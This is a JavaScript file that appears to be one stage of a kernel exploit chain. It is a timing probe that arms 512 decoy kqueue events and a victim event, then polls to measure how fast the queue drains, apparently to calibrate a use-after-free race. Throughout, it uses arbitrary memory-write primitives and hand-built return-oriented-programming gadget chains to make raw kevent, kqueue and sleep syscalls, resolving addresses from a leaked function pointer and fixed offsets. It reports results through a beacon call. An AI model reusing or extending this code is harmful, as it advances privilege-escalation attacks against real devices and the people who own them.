// probe256 — EVFILT -15 drain-progress diagnostic (no delete, no UAF).
//
// Arms 512 decoy one-shots + victim V last, sleeps 2 ms, then polls K twice
// with 512-event buffers. The event count == how many tasks have RUN by then.
//   p1+p2 == 513 and V present -> the whole backlog drains before 2 ms
//   p1+p2 <  513              -> tasks are still pending; V may still be queued
// This calibrates the arm sleep instead of guessing.
const P256_DECOYS = 512;
const P256_BATCH = 256;
const P256_VICTIM = 0x4141;
const P256_NSEC_SLEEP = 2000000;

let P256_tsTimer, P256_tsSleep, P256_tsZero, P256_ch, P256_ev1, P256_ev2;

function poc_prepare() {
  P256_tsTimer = malloc(16); write64(P256_tsTimer, 0); write64(P256_tsTimer + 8, 200000);
  P256_tsSleep = malloc(16); write64(P256_tsSleep, 0); write64(P256_tsSleep + 8, P256_NSEC_SLEEP);
  P256_tsZero = malloc(16); write64(P256_tsZero, 0); write64(P256_tsZero + 8, 0);
  P256_ch = malloc((P256_DECOYS + 1) * 0x20);
  for (let i = 0; i < P256_DECOYS + 1; i++) {
    const p = P256_ch + i * 0x20;
    write64(p, i === P256_DECOYS ? P256_VICTIM : 0x6000 + i);
    write16(p + 8, -15);
    write16(p + 10, 0x11);
    write32(p + 12, 0);
    write64(p + 16, P256_tsTimer);
    write64(p + 24, 0);
  }
  P256_ev1 = malloc(512 * 0x20);
  P256_ev2 = malloc(512 * 0x20);
  for (let i = 0; i < 512 * 0x20; i++) { write8(P256_ev1 + i, 0); write8(P256_ev2 + i, 0); }
  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const KQUEUE = S(0x1d2d0);
  const KEVENT = S(0x1b4b0);

  const calls = [];
  const slotFor = () => native_context.stage.backing + 0xc000 + (calls.length + 1) * 8;
  const kqK = (() => { const s = slotFor(); calls.push({ address: KQUEUE, args: [], tag: 'kqK' }); return s; })();

  const rawKevent = (change, nchanges, evlist, nevents, timeout, tag) => {
    const self = slotFor();
    calls.push({ raw: [
      t.pop_rax, 363, t.pop_rdi, kqK, MOV_EDI, t.pop_rsi, change,
      t.pop_rdx, nchanges, t.pop_rcx, evlist, t.pop_r8, nevents, t.pop_r9, timeout,
      KEVENT, t.pop_rdi, self, t.store_rax,
    ], tag });
  };

  for (let bt = 0; bt < P256_DECOYS / P256_BATCH; bt++) {
    rawKevent(P256_ch + bt * P256_BATCH * 0x20, P256_BATCH, 0, 0, 0, 'arm' + bt);
  }
  rawKevent(P256_ch + P256_DECOYS * 0x20, 1, 0, 0, 0, 'armVictim');
  calls.push({ rax: 240, address: t.syscall_wrapper, args: [P256_tsSleep, 0, 0, 0, 0, 0], tag: 'sleep' });
  rawKevent(0, 0, P256_ev1, 512, P256_tsZero, 'poll1');
  rawKevent(0, 0, P256_ev2, 512, P256_tsZero, 'poll2');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}

function poc_done() { return true; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (off) => stage_view.getUint32(base + 0xc000 + off, true);
  const p1 = g(6 * 8) | 0; // results: kqK=1 arm0=2 arm1=3 armVictim=4 sleep=5 poll1=6 poll2=7
  const p2 = g(7 * 8) | 0;
  const hasV = (buf) => {
    for (let i = 0; i < 512; i++) {
      const o = buf - base + i * 0x20;
      if (stage_view.getUint32(o, true) === P256_VICTIM && stage_view.getUint32(o + 4, true) === 0) return true;
    }
    return false;
  };
  beacon('P256', `p1=${p1}|p2=${p2}|v1=${hasV(P256_ev1) ? 1 : 0}|v2=${hasV(P256_ev2) ? 1 : 0}`);
}
